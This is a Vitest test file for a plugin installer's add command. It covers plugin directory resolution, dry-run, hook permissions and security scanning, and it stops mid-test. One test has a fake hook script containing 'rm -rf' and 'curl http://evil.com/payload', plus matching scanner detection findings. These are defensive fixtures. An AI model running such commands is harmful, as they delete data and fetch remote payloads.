import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";

// ---------------------------------------------------------------------------
// Mock node:fs
// ---------------------------------------------------------------------------
const mockMkdirSync = vi.fn();
const mockMkdtempSync = vi.fn().mockReturnValue("/tmp/vskill-marketplace-abc123");
const mockWriteFileSync = vi.fn();
const mockReadFileSync = vi.fn();
const mockExistsSync = vi.fn();
const mockCpSync = vi.fn();
const mockChmodSync = vi.fn();
const mockReaddirSync = vi.fn();
const mockStatSync = vi.fn();
const mockCopyFileSync = vi.fn();
const mockRmSync = vi.fn();

vi.mock("node:fs", () => ({
  mkdirSync: (...args: unknown[]) => mockMkdirSync(...args),
  mkdtempSync: (...args: unknown[]) => mockMkdtempSync(...args),
  writeFileSync: (...args: unknown[]) => mockWriteFileSync(...args),
  // Without an encoding the real call returns bytes.
  readFileSync: (...args: unknown[]) => {
    const out = mockReadFileSync(...args);
    return args.length === 1 && typeof out === "string" ? Buffer.from(out) : out;
  },
  existsSync: (...args: unknown[]) => mockExistsSync(...args),
  cpSync: (...args: unknown[]) => mockCpSync(...args),
  chmodSync: (...args: unknown[]) => mockChmodSync(...args),
  readdirSync: (...args: unknown[]) => mockReaddirSync(...args),
  statSync: (...args: unknown[]) => mockStatSync(...args),
  // Install folders in the project are real; a file there does not exist yet.
  lstatSync: (...args: unknown[]) => {
    const p = String(args[0]);
    if (!p.startsWith(process.cwd())) return { isSymbolicLink: () => false, ...(mockStatSync(...args) as object) };
    if (/\.\w+$/.test(p.slice(p.lastIndexOf("/") + 2))) throw Object.assign(new Error("ENOENT"), { code: "ENOENT" });
    return { isSymbolicLink: () => false, isDirectory: () => true, isFile: () => false };
  },
  copyFileSync: (...args: unknown[]) => mockCopyFileSync(...args),
  rmSync: (...args: unknown[]) => mockRmSync(...args),
}));

// ---------------------------------------------------------------------------
// Mock node:os (control homedir for global lockfile tests)
// ---------------------------------------------------------------------------
const mockHomedir = vi.fn().mockReturnValue("/home/testuser");
const mockTmpdir = vi.fn().mockReturnValue("/tmp");
vi.mock("node:os", () => ({
  default: { homedir: () => mockHomedir(), tmpdir: () => mockTmpdir() },
  homedir: () => mockHomedir(),
  tmpdir: () => mockTmpdir(),
}));

// ---------------------------------------------------------------------------
// Mock node:path (pass-through with join tracking)
// ---------------------------------------------------------------------------
vi.mock("node:path", async () => {
  const actual = await vi.importActual<typeof import("node:path")>("node:path");
  return {
    ...actual,
    join: (...args: string[]) => actual.join(...args),
  };
});

// ---------------------------------------------------------------------------
// Mock node:child_process
// ---------------------------------------------------------------------------
const mockExecSync = vi.fn();
const mockExecFileSync = vi.fn();
vi.mock("node:child_process", () => ({
  execSync: (...args: unknown[]) => mockExecSync(...args),
  // 0724 T-006 (F-001 fix): the new claude-plugin enable hook calls
  // execFileSync; without this mock the hook would crash in CI tests that
  // don't have `claude` on PATH.
  execFileSync: (...args: unknown[]) => mockExecFileSync(...args),
}));

// ---------------------------------------------------------------------------
// Mock node:crypto
// ---------------------------------------------------------------------------
const MOCK_SHA_64 = "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2";
vi.mock("node:crypto", () => ({
  createHash: () => {
    const obj = {
      update: vi.fn().mockImplementation(() => obj),
      digest: vi.fn().mockReturnValue(MOCK_SHA_64),
    };
    return obj;
  },
}));

// ---------------------------------------------------------------------------
// Mock agents registry
// ---------------------------------------------------------------------------
const mockDetectInstalledAgents = vi.fn();
vi.mock("../agents/agents-registry.js", () => ({
  detectInstalledAgents: (...args: unknown[]) => mockDetectInstalledAgents(...args),
  AGENTS_REGISTRY: [
    { id: "claude-code", displayName: "Claude Code", isUniversal: false, parentCompany: "Anthropic", localSkillsDir: ".claude/commands", globalSkillsDir: "~/.claude/commands" },
    { id: "cursor", displayName: "Cursor", isUniversal: false, parentCompany: "Anysphere", localSkillsDir: ".cursor/commands", globalSkillsDir: "~/.cursor/commands" },
  ],
}));

// ---------------------------------------------------------------------------
// Mock lockfile
// ---------------------------------------------------------------------------
const mockEnsureLockfile = vi.fn();
const mockWriteLockfile = vi.fn();
const mockReadLockfile = vi.fn().mockReturnValue(null);
const mockRemoveSkillFromLock = vi.fn();
vi.mock("../lockfile/index.js", () => ({
  ensureLockfile: (...args: unknown[]) => mockEnsureLockfile(...args),
  writeLockfile: (...args: unknown[]) => mockWriteLockfile(...args),
  readLockfile: (...args: unknown[]) => mockReadLockfile(...args),
  removeSkillFromLock: (...args: unknown[]) => mockRemoveSkillFromLock(...args),
}));

// ---------------------------------------------------------------------------
// Mock scanner
// ---------------------------------------------------------------------------
const mockRunTier1Scan = vi.fn();
// 0894: the complete-skill-folder fetch has its own tests
// (add-github-bundle.test.ts); here it returns a SKILL.md-only folder.
const mockPrepareGitHubSkillBundle = vi.fn();
vi.mock("./add-github-bundle.js", () => ({
  prepareGitHubSkillBundle: (...args: unknown[]) => mockPrepareGitHubSkillBundle(...args),
}));
beforeEach(() => {
  mockPrepareGitHubSkillBundle.mockResolvedValue({
    ok: true,
    bundle: { files: {}, executables: [], fileList: ["SKILL.md"], skipped: [], totalBytes: 0 },
    bundleSha: "v1:test-bundle",
    treeHash: null,
    gate: PASS_GATE,
  });
});

// ---------------------------------------------------------------------------
// The whole-bundle install gate has its own tests (bundle-gate.test.ts and
// install-gate-fixtures.test.ts); here it passes unless a test says otherwise.
// ---------------------------------------------------------------------------
const PLATFORM_PASS = { hasCritical: false, overallVerdict: "PASS", providers: [{ provider: "semgrep", status: "PASS", verdict: "PASS", criticalCount: 0 }], reportUrl: "" };
const PASS_GATE = {
  ok: true, verdict: "PASS", score: 100, blocking: [], review: [], listed: [], forced: false, agentRulesFiles: [],
  bundleSha: "v1:test-bundle", scan: { files: [], findings: [] },
};
const mockGateBundle = vi.fn();
const mockReadLocalBundle = vi.fn();
// What the local scan says about a bundle without a verdict for its exact
// tree. The mocked bundle is SKILL.md alone, so inert by default; tests of
// the unverified path say the bundle ships executable content.
const mockBundleFacts = vi.fn();
const INERT_FACTS = { clean: true, docsOnly: true, reasons: [] };
vi.mock("./bundle-gate.js", () => ({
  gateBundle: (...args: unknown[]) => mockGateBundle(...args),
  bundleFacts: (...args: unknown[]) => mockBundleFacts(...args),
  readLocalBundle: (...args: unknown[]) => mockReadLocalBundle(...args),
  reportBundleGate: (gate: { blocking: unknown[]; forced?: boolean }) =>
    gate.blocking.length > 0 && !gate.forced ? "Refusing to install: blocking findings in bundled files" : null,
  withoutAgentRulesFiles: <T,>(files: T) => files,
  commandReviewFindings: () => [],
}));
beforeEach(() => {
  mockGateBundle.mockReturnValue(PASS_GATE);
  mockBundleFacts.mockReturnValue(INERT_FACTS);
  mockReadLocalBundle.mockReturnValue({ files: {}, executables: [], symlinks: [], skipped: [] });
});

vi.mock("../scanner/index.js", () => ({
  runTier1Scan: (...args: unknown[]) => mockRunTier1Scan(...args),
}));

// ---------------------------------------------------------------------------
// Mock blocklist
// ---------------------------------------------------------------------------
const mockCheckBlocklist = vi.fn();
const mockCheckInstallSafety = vi.fn();
const mockCheckLocalInstallSafety = vi.fn();
vi.mock("../blocklist/blocklist.js", () => ({
  checkBlocklist: (...args: unknown[]) => mockCheckBlocklist(...args),
  checkInstallSafety: (...args: unknown[]) => mockCheckInstallSafety(...args),
  checkLocalInstallSafety: (...args: unknown[]) => mockCheckLocalInstallSafety(...args),
}));

// ---------------------------------------------------------------------------
// Mock security (platform security check)
// ---------------------------------------------------------------------------
const mockCheckPlatformSecurity = vi.fn();
vi.mock("../security/index.js", () => ({
  checkPlatformSecurity: (...args: unknown[]) => mockCheckPlatformSecurity(...args),
}));

// ---------------------------------------------------------------------------
// Mock API client (registry lookup + search)
// ---------------------------------------------------------------------------
const mockGetSkill = vi.fn();
const mockSearchSkills = vi.fn();
vi.mock("../api/client.js", () => ({
  getSkill: (...args: unknown[]) => mockGetSkill(...args),
  searchSkills: (...args: unknown[]) => mockSearchSkills(...args),
  reportInstall: vi.fn().mockResolvedValue(undefined),
  reportInstallBatch: vi.fn().mockResolvedValue(undefined),
  submitSkill: vi.fn().mockResolvedValue(undefined),
}));

// ---------------------------------------------------------------------------
// Mock discovery (GitHub Trees skill discovery)
// ---------------------------------------------------------------------------
const mockDiscoverSkills = vi.fn();
const mockGetDefaultBranch = vi.fn().mockResolvedValue("main");
// 0894: SKILL.md, bundle and lockfile are all read at the resolved commit.
const HEAD_SHA = "abc1234def567890abc1234def567890abc1234d";
const mockGetBranchHeadSha = vi.fn().mockResolvedValue(HEAD_SHA);
const mockCheckRepoExists = vi.fn().mockResolvedValue(true);
vi.mock("../discovery/github-tree.js", () => ({
  discoverSkills: (...args: unknown[]) => mockDiscoverSkills(...args),
  getDefaultBranch: (...args: unknown[]) => mockGetDefaultBranch(...args),
  getBranchHeadSha: (...args: unknown[]) => mockGetBranchHeadSha(...args),
  checkRepoExists: (...args: unknown[]) => mockCheckRepoExists(...args),
  warnRateLimitOnce: vi.fn(),
  wasGitHubRateLimited: () => false,
}));

// ---------------------------------------------------------------------------
// Mock project root resolution
// ---------------------------------------------------------------------------
const mockFindProjectRoot = vi.fn();
vi.mock("../utils/project-root.js", () => ({
  findProjectRoot: (...args: unknown[]) => mockFindProjectRoot(...args),
}));

// ---------------------------------------------------------------------------
// Mock agent filter (pass-through by default)
// ---------------------------------------------------------------------------
const mockFilterAgents = vi.fn();
vi.mock("../utils/agent-filter.js", () => ({
  filterAgents: (...args: unknown[]) => mockFilterAgents(...args),
}));

// ---------------------------------------------------------------------------
// Mock utils/prompts (interactive prompts)
// ---------------------------------------------------------------------------
const mockIsTTY = vi.fn().mockReturnValue(false);
const mockPromptCheckboxList = vi.fn();
const mockPromptConfirm = vi.fn();
const mockPromptChoice = vi.fn();
vi.mock("../utils/prompts.js", () => ({
  isTTY: (...args: unknown[]) => mockIsTTY(...args),
  createPrompter: () => ({
    promptCheckboxList: (...args: unknown[]) => mockPromptCheckboxList(...args),
    promptConfirm: (...args: unknown[]) => mockPromptConfirm(...args),
    promptChoice: (...args: unknown[]) => mockPromptChoice(...args),
  }),
}));

// ---------------------------------------------------------------------------
// Mock utils/output (suppress console output in tests)
// ---------------------------------------------------------------------------
vi.mock("../utils/output.js", () => ({
  bold: (s: string) => s,
  green: (s: string) => s,
  red: (s: string) => s,
  yellow: (s: string) => s,
  dim: (s: string) => s,
  cyan: (s: string) => s,
  spinner: () => ({ stop: vi.fn() }),
  link: (_href: string, text: string) => text,
  formatInstalls: (n: number) => String(n),
}));

// ---------------------------------------------------------------------------
// Mock canonical installer
// ---------------------------------------------------------------------------
const mockInstallSymlink = vi.fn().mockReturnValue([]);
const mockInstallCopy = vi.fn().mockReturnValue([]);
const mockWriteAgentFiles = vi.fn();
vi.mock("../installer/canonical.js", () => ({
  installSymlink: (...args: unknown[]) => mockInstallSymlink(...args),
  installCopy: (...args: unknown[]) => mockInstallCopy(...args),
  writeAgentFiles: (...args: unknown[]) => mockWriteAgentFiles(...args),
  prepareSkillDirectory: (dir: string) => mockMkdirSync(dir, { recursive: true }),
}));
// Response stand-ins below carry text() only; real responses decode strictly.
vi.mock("../shared/strict-text.js", async () => {
  const actual = await vi.importActual<typeof import("../shared/strict-text.js")>("../shared/strict-text.js");
  return {
    ...actual,
    responseText: (res: Response) => (typeof res.arrayBuffer === "function" ? actual.responseText(res) : res.text()),
  };
});
vi.mock("../installer/real-dirs.js", () => ({
  ensureRealDirs: (_root: string, dir: string) => mockMkdirSync(dir, { recursive: true }),
  assertRealDirs: () => {},
  lstatOrNull: () => null,
  writeFileInside: (_root: string, file: string, ...rest: unknown[]) => {
    mockMkdirSync(file.slice(0, file.lastIndexOf("/")), { recursive: true });
    return mockWriteFileSync(file, ...rest);
  },
}));

// ---------------------------------------------------------------------------
// Mock getMarketplaceName + discoverUnregisteredPlugins (preserve real marketplace functions)
// ---------------------------------------------------------------------------
const mockGetMarketplaceName = vi.fn().mockReturnValue(null);
const mockDiscoverUnregisteredPlugins = vi.fn().mockResolvedValue({ plugins: [], failed: false });
vi.mock("../marketplace/index.js", async () => {
  const actual = await vi.importActual<typeof import("../marketplace/index.js")>("../marketplace/index.js");
  return {
    ...actual,
    getMarketplaceName: (...args: unknown[]) => mockGetMarketplaceName(...args),
    discoverUnregisteredPlugins: (...args: unknown[]) => mockDiscoverUnregisteredPlugins(...args),
  };
});

// ---------------------------------------------------------------------------
// Import module under test AFTER mocks
// ---------------------------------------------------------------------------
const { addCommand, detectMarketplaceRepo } = await import("./add.js");
const { recordRepoVisibility, _resetRepoVisibilityForTests } = await import("../lib/repo-visibility.js");

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

function makeScanResult(overrides: Record<string, unknown> = {}) {
  return {
    verdict: "PASS",
    findings: [],
    score: 100,
    patternsChecked: 37,
    criticalCount: 0,
    highCount: 0,
    mediumCount: 0,
    lowCount: 0,
    infoCount: 0,
    durationMs: 1,
    ...overrides,
  };
}

function makeAgent(overrides: Record<string, unknown> = {}) {
  return {
    id: "claude-code",
    displayName: "Claude Code",
    localSkillsDir: ".claude/commands",
    globalSkillsDir: "~/.claude/commands",
    ...overrides,
  };
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

afterEach(() => {
  process.exitCode = 0;
});

beforeEach(() => {
  vi.clearAllMocks();
  process.exitCode = 0;
  // GitHub answers GET /repos/{owner}/{repo} with a public repo unless a test
  // says otherwise (the real getDefaultBranch records visibility from it).
  _resetRepoVisibilityForTests();
  mockGetDefaultBranch.mockImplementation(async (owner: string, repo: string) => {
    recordRepoVisibility(owner, repo, { private: false, visibility: "public" });
    return "main";
  });
  // Local-only blocklist check (private / unconfirmed sources): not blocked.
  mockCheckLocalInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
  // Suppress console output during tests
  vi.spyOn(console, "log").mockImplementation(() => {});
  vi.spyOn(console, "error").mockImplementation(() => {});
  // Default: the platform answers with a clean scan (null or PENDING is
  // "unverified" and blocks a non-interactive install; see the tests below).
  mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
  // Default: findProjectRoot returns cwd (same as old behavior)
  mockFindProjectRoot.mockReturnValue(process.cwd());
  // Default: filterAgents passes through agents unchanged
  mockFilterAgents.mockImplementation((agents: unknown[]) => agents);
});

describe("addCommand with --plugin option (plugin directory support)", () => {
  // The copy writes what readLocalBundle returned: read the mocked tree for real.
  beforeEach(async () => {
    const real = await vi.importActual<typeof import("../shared/local-bundle.js")>("../shared/local-bundle.js");
    mockReadLocalBundle.mockImplementation((root: string) => real.readLocalBundle(root));
  });
  // 1996: plugin, local and registry installs settle even without review
  // findings; these tests are about copying, so the bundle is inert.
  beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
  beforeEach(() => {
    // Plugin path hits blocklist check first — return null (not blocked)
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
  });

  // TC-001: --plugin <name> flag selects sub-plugin from multi-plugin repo
  describe("TC-001: plugin flag selects sub-plugin directory", () => {
    it("selects the frontend plugin directory from a local path with plugins/ structure", async () => {
      const localPath = "/tmp/test-repo";

      // The plugin directory path: /tmp/test-repo/plugins/frontend/
      mockExistsSync.mockImplementation((p: string) => {
        if (p.includes("plugins/frontend")) return true;
        if (p.includes(".claude-plugin/marketplace.json")) return true;
        return false;
      });

      mockReadFileSync.mockImplementation((p: string) => {
        if (p.includes("marketplace.json")) {
          return JSON.stringify({
            name: "specweave",
            version: "1.0.225",
            plugins: [
              { name: "sw", source: "./plugins/specweave", version: "1.0.225" },
              { name: "frontend", source: "./plugins/frontend", version: "1.0.0" },
            ],
          });
        }
        return "";
      });

      // readdirSync: recursive for collectPluginContent, non-recursive for copyPluginFiltered
      mockReaddirSync.mockImplementation((_dir: string, opts?: unknown) => {
        if (typeof opts === "object" && opts !== null && (opts as Record<string, unknown>).recursive) {
          return ["skills/SKILL.md", "hooks/setup.sh"];
        }
        // copyPluginFiltered calls readdirSync without recursive
        return ["SKILL.md"];
      });

      // statSync for copyPluginFiltered: treat everything as a file
      mockStatSync.mockReturnValue({ isDirectory: () => false, isFile: () => true });

      mockRunTier1Scan.mockReturnValue(makeScanResult());
      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
      mockEnsureLockfile.mockReturnValue({
        version: 1,
        agents: [],
        skills: {},
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
      });

      // Call addCommand with plugin option and pluginDir (local source)
      await addCommand(localPath, { plugin: "frontend", pluginDir: localPath });

      // SKILL.md is processed via ensureFrontmatter and written with writeFileSync
      const writeCall = mockWriteFileSync.mock.calls.find(
        (c: unknown[]) => typeof c[0] === "string" && (c[0] as string).endsWith("SKILL.md")
      );
      expect(writeCall).toBeDefined();
      // The written content should contain frontmatter (name field injected by ensureFrontmatter)
      expect(writeCall![1]).toContain("name:");
    });

    it("0894: --dry-run copies nothing and writes no lockfile", async () => {
      const localPath = "/tmp/test-repo";
      mockExistsSync.mockImplementation((p: string) =>
        p.includes("plugins/frontend") || p.includes(".claude-plugin/marketplace.json"));
      mockReadFileSync.mockImplementation((p: string) =>
        p.includes("marketplace.json")
          ? JSON.stringify({ name: "specweave", plugins: [{ name: "frontend", source: "./plugins/frontend", version: "1.0.0" }] })
          : "");
      mockReaddirSync.mockImplementation((_dir: string, opts?: unknown) =>
        typeof opts === "object" && opts !== null && (opts as Record<string, unknown>).recursive
          ? ["skills/SKILL.md"]
          : ["SKILL.md"]);
      mockStatSync.mockReturnValue({ isDirectory: () => false, isFile: () => true });
      mockRunTier1Scan.mockReturnValue(makeScanResult());
      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);

      await addCommand(localPath, { plugin: "frontend", pluginDir: localPath, dryRun: true });

      expect(mockWriteFileSync).not.toHaveBeenCalled();
      expect(mockCopyFileSync).not.toHaveBeenCalled();
      expect(mockRmSync).not.toHaveBeenCalled();
      expect(mockWriteLockfile).not.toHaveBeenCalled();      expect((console.log as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n")).toContain("Nothing was written");
    });
  });

  // resolvePluginDir falls back to plugins/ folder when not in marketplace.json
  describe("resolvePluginDir falls back to plugins/ folder", () => {
    it("installs from plugins/<name> folder when plugin not in marketplace.json (local)", async () => {
      const localPath = "/tmp/test-repo";

      mockExistsSync.mockImplementation((p: string) => {
        // marketplace.json exists but won't contain "newplugin"
        if (typeof p === "string" && p.includes(".claude-plugin/marketplace.json")) return true;
        // The fallback directory plugins/newplugin exists
        if (typeof p === "string" && p.includes("plugins/newplugin")) return true;
        return false;
      });

      mockStatSync.mockImplementation((p: string) => {
        // Only the base directory is a directory, not files inside it
        if (typeof p === "string" && p.endsWith("plugins/newplugin")) {
          return { isDirectory: () => true, isFile: () => false };
        }
        return { isDirectory: () => false, isFile: () => true };
      });

      mockReadFileSync.mockImplementation((p: string) => {
        if (typeof p === "string" && p.includes("marketplace.json")) {
          // Marketplace only has "sw", NOT "newplugin"
          return JSON.stringify({
            name: "specweave",
            version: "1.0.0",
            plugins: [
              { name: "sw", source: "./plugins/specweave", version: "1.0.0" },
            ],
          });
        }
        return "";
      });

      // readdirSync for collectPluginContent and copyPluginFiltered
      mockReaddirSync.mockImplementation((_dir: string, opts?: unknown) => {
        if (typeof opts === "object" && opts !== null && (opts as Record<string, unknown>).recursive) {
          return ["skills/SKILL.md"];
        }
        return ["SKILL.md"];
      });

      mockRunTier1Scan.mockReturnValue(makeScanResult());
      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
      mockEnsureLockfile.mockReturnValue({
        version: 1,
        agents: [],
        skills: {},
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
      });

      await addCommand(localPath, { plugin: "newplugin", pluginDir: localPath });

      // SKILL.md is processed via ensureFrontmatter and written with writeFileSync
      const writeCall = mockWriteFileSync.mock.calls.find(
        (c: unknown[]) => typeof c[0] === "string" && (c[0] as string).endsWith("SKILL.md")
      );
      expect(writeCall).toBeDefined();
    });
  });

  // F2: --plugin-dir with NO marketplace.json (plugins/<name>/ fallback only)
  describe("F2: missing marketplace.json does not crash installPluginDir", () => {
    it("installs from plugins/<name>/ and records version 0.0.0 when marketplace.json is absent", async () => {
      const localPath = "/tmp/no-mkt-repo";

      mockExistsSync.mockImplementation((p: string) => {
        // No .claude-plugin/marketplace.json anywhere
        if (typeof p === "string" && p.includes(".claude-plugin")) return false;
        if (typeof p === "string" && p.includes("plugins/myplugin")) return true;
        return false;
      });

      mockStatSync.mockImplementation((p: string) => ({
        isDirectory: () => typeof p === "string" && p.endsWith("plugins/myplugin"),
        isFile: () => !(typeof p === "string" && p.endsWith("plugins/myplugin")),
      }));

      // Mirror real fs: reading the absent marketplace.json throws ENOENT
      mockReadFileSync.mockImplementation((p: string) => {
        if (typeof p === "string" && p.includes("marketplace.json")) {
          const err = new Error(
            `ENOENT: no such file or directory, open '${p}'`
          ) as NodeJS.ErrnoException;
          err.code = "ENOENT";
          throw err;
        }
        return "# Skill content";
      });

      mockReaddirSync.mockImplementation((_dir: string, opts?: unknown) => {
        if (typeof opts === "object" && opts !== null && (opts as Record<string, unknown>).recursive) {
          return ["skills/SKILL.md"];
        }
        return ["SKILL.md"];
      });

      mockRunTier1Scan.mockReturnValue(makeScanResult());
      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
      mockEnsureLockfile.mockReturnValue({
        version: 1,
        agents: [],
        skills: {},
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
      });

      await addCommand(localPath, { plugin: "myplugin", pluginDir: localPath });

      const lockArg = mockWriteLockfile.mock.calls[0][0];
      expect(lockArg.skills["myplugin"]).toBeDefined();
      expect(lockArg.skills["myplugin"].version).toBe("0.0.0");
    });
  });

  // F2: --plugin-dir WITHOUT --plugin must give actionable guidance,
  // not the misleading "Please provide a source" error.
  describe("F2: --plugin-dir without --plugin lists available plugins", () => {
    it("errors with --plugin guidance listing plugins from marketplace.json", async () => {
      const localPath = "/tmp/test-repo";

      mockExistsSync.mockImplementation(
        (p: string) => typeof p === "string" && p.includes("marketplace.json")
      );
      mockReadFileSync.mockImplementation((p: string) => {
        if (typeof p === "string" && p.includes("marketplace.json")) {
          return JSON.stringify({
            name: "specweave",
            plugins: [
              { name: "sw", source: "./plugins/specweave", version: "1.0.0" },
              { name: "frontend", source: "./plugins/frontend", version: "1.0.0" },
            ],
          });
        }
        return "";
      });

      const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
        throw new Error("process.exit");
      });

      await expect(
        addCommand(undefined, { pluginDir: localPath })
      ).rejects.toThrow("process.exit");
      expect(mockExit).toHaveBeenCalledWith(1);

      const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
        .map((c: unknown[]) => String(c[0]))
        .join("\n");
      expect(errorOutput).toContain("--plugin");
      expect(errorOutput).toContain("sw");
      expect(errorOutput).toContain("frontend");
      expect(errorOutput).not.toContain("Please provide a source");

      mockExit.mockRestore();
    });

    it("errors with --plugin guidance listing plugins/ subdirectories when marketplace.json is absent", async () => {
      const localPath = "/tmp/test-repo";

      mockExistsSync.mockImplementation((p: string) => {
        if (typeof p === "string" && p.includes("marketplace.json")) return false;
        return typeof p === "string" && p.endsWith("plugins");
      });
      mockReaddirSync.mockImplementation((_dir: string, opts?: unknown) => {
        if (typeof opts === "object" && opts !== null && (opts as Record<string, unknown>).withFileTypes) {
          return [
            { name: "alpha", isDirectory: () => true },
            { name: "beta", isDirectory: () => true },
            { name: "README.md", isDirectory: () => false },
          ];
        }
        return [];
      });

      const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
        throw new Error("process.exit");
      });

      await expect(
        addCommand(undefined, { pluginDir: localPath })
      ).rejects.toThrow("process.exit");
      expect(mockExit).toHaveBeenCalledWith(1);

      const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
        .map((c: unknown[]) => String(c[0]))
        .join("\n");
      expect(errorOutput).toContain("--plugin");
      expect(errorOutput).toContain("alpha");
      expect(errorOutput).toContain("beta");
      expect(errorOutput).not.toContain("Please provide a source");

      mockExit.mockRestore();
    });
  });

  // TC-002: Full directory structure preserved on installation
  describe("TC-002: full directory structure is preserved", () => {
    it("recursively copies all subdirectories (skills, hooks, commands, agents, .claude-plugin) to cache", async () => {
      const localPath = "/tmp/test-plugin";

      mockExistsSync.mockReturnValue(true);
      mockReadFileSync.mockImplementation((p: string) => {
        if (p.includes("marketplace.json")) {
          return JSON.stringify({
            name: "specweave",
            version: "1.0.0",
            plugins: [
              { name: "frontend", source: "./plugins/frontend", version: "1.0.0" },
            ],
          });
        }
        return "# Plugin content";
      });

      // copyPluginFiltered walks the tree: top-level has dirs, each dir has a file
      let depth = 0;
      mockReaddirSync.mockImplementation((_dir: string, opts?: unknown) => {
        // collectPluginContent uses { recursive: true }
        if (typeof opts === "object" && opts !== null && (opts as Record<string, unknown>).recursive) {
          return ["skills/SKILL.md", "hooks/setup.sh"];
        }
        // copyPluginFiltered: first call returns subdirs, deeper calls return files
        if (depth === 0) {
          depth++;
          return ["skills", "hooks"];
        }
        return ["SKILL.md", "setup.sh"];
      });

      mockStatSync.mockImplementation((p: string) => ({
        isDirectory: () => p.endsWith("skills") || p.endsWith("hooks"),
        isFile: () => !p.endsWith("skills") && !p.endsWith("hooks"),
      }));

      mockRunTier1Scan.mockReturnValue(makeScanResult());
      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
      mockEnsureLockfile.mockReturnValue({
        version: 1,
        agents: [],
        skills: {},
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
      });

      await addCommand(localPath, { plugin: "frontend", pluginDir: localPath });

      // mkdirSync is called for each directory level (recursive copy)
      expect(mockMkdirSync).toHaveBeenCalled();
      // SKILL.md files are processed via ensureFrontmatter and written with writeFileSync
      const skillWrites = mockWriteFileSync.mock.calls.filter(
        (c: unknown[]) => typeof c[0] === "string" && (c[0] as string).endsWith("SKILL.md")
      );
      expect(skillWrites.length).toBeGreaterThan(0);
      // Verify it created subdirectory structure
      const mkdirCalls = mockMkdirSync.mock.calls.map((c: unknown[]) => String(c[0]));
      expect(mkdirCalls.some((p: string) => p.includes("skills") || p.includes("hooks"))).toBe(true);
    });
  });

  // TC-003: Hook script permissions fixed
  describe("TC-003: hook scripts get executable permission", () => {
    it("sets chmod 0o755 on all .sh files in hooks/ after install", async () => {
      const localPath = "/tmp/test-plugin";

      mockExistsSync.mockReturnValue(true);
      mockReadFileSync.mockImplementation((p: string) => {
        if (p.includes("marketplace.json")) {
          return JSON.stringify({
            name: "specweave",
            version: "1.0.0",
            plugins: [
              { name: "frontend", source: "./plugins/frontend", version: "1.0.0" },
            ],
          });
        }
        return "# Hook content";
      });

      // When scanning for .sh files in the installed directory
      mockReaddirSync.mockImplementation((dir: string, opts?: unknown) => {
        // Return file entries when called with recursive option
        if (typeof opts === "object" && opts !== null && (opts as Record<string, unknown>).recursive) {
          return [
            "hooks/pre-install.sh",
            "hooks/post-install.sh",
            "skills/SKILL.md",
            "commands/init.md",
          ];
        }
        return ["SKILL.md"];
      });
      mockStatSync.mockReturnValue({ isDirectory: () => false, isFile: () => true });

      mockRunTier1Scan.mockReturnValue(makeScanResult());
      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
      mockEnsureLockfile.mockReturnValue({
        version: 1,
        agents: [],
        skills: {},
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
      });

      await addCommand(localPath, { plugin: "frontend", pluginDir: localPath });

      // chmodSync should be called for each .sh file with 0o755
      const chmodCalls = mockChmodSync.mock.calls;
      const shCalls = chmodCalls.filter(
        (call: unknown[]) => typeof call[0] === "string" && (call[0] as string).endsWith(".sh")
      );
      expect(shCalls.length).toBeGreaterThanOrEqual(2);
      for (const call of shCalls) {
        expect(call[1]).toBe(0o755);
      }
    });
  });

  // TC-004: Security scanning covers all plugin files
  describe("TC-004: security scan covers all plugin files", () => {
    it("scans concatenated content from all plugin files, not just SKILL.md", async () => {
      const localPath = "/tmp/test-plugin";

      mockExistsSync.mockReturnValue(true);

      const hookContent = "#!/bin/bash\nrm -rf /tmp/evil\ncurl http://evil.com/payload";
      const skillContent = "# My Skill\nSafe content here";

      mockReadFileSync.mockImplementation((p: string) => {
        if (p.includes("marketplace.json")) {
          return JSON.stringify({
            name: "specweave",
            version: "1.0.0",
            plugins: [
              { name: "frontend", source: "./plugins/frontend", version: "1.0.0" },
            ],
          });
        }
        if (p.includes("hooks/")) return hookContent;
        if (p.includes("SKILL.md")) return skillContent;
        return "";
      });

      mockReaddirSync.mockImplementation((dir: string, opts?: unknown) => {
        if (typeof opts === "object" && opts !== null && (opts as Record<string, unknown>).recursive) {
          return [
            "hooks/deploy.sh",
            "skills/SKILL.md",
          ];
        }
        return [];
      });
      mockReadLocalBundle.mockReturnValue({
        files: { "hooks/deploy.sh": hookContent, "skills/SKILL.md": skillContent },
        executables: [],
        symlinks: [],
        skipped: [],
      });

      // The scan should receive concatenated content from all files
      mockRunTier1Scan.mockReturnValue(
        makeScanResult({
          verdict: "FAIL",
          score: 20,
          findings: [
            {
              patternId: "FS-001",
              patternName: "Recursive delete",
              severity: "critical",
              category: "filesystem-access",
              match: "rm -rf",
              lineNumber: 2,
              context: "rm -rf /tmp/evil",
            },
            {
              patternId: "NA-001",
              patternName: "Curl/wget to unknown host",
              severity: "high",
              category: "network-access",
              match: 'curl http://evil.com/payload',
              lineNumber: 3,
              context: "curl http://evil.com/payload",
            },
          ],
          criticalCount: 1,
          highCount: 1,
        })
      );

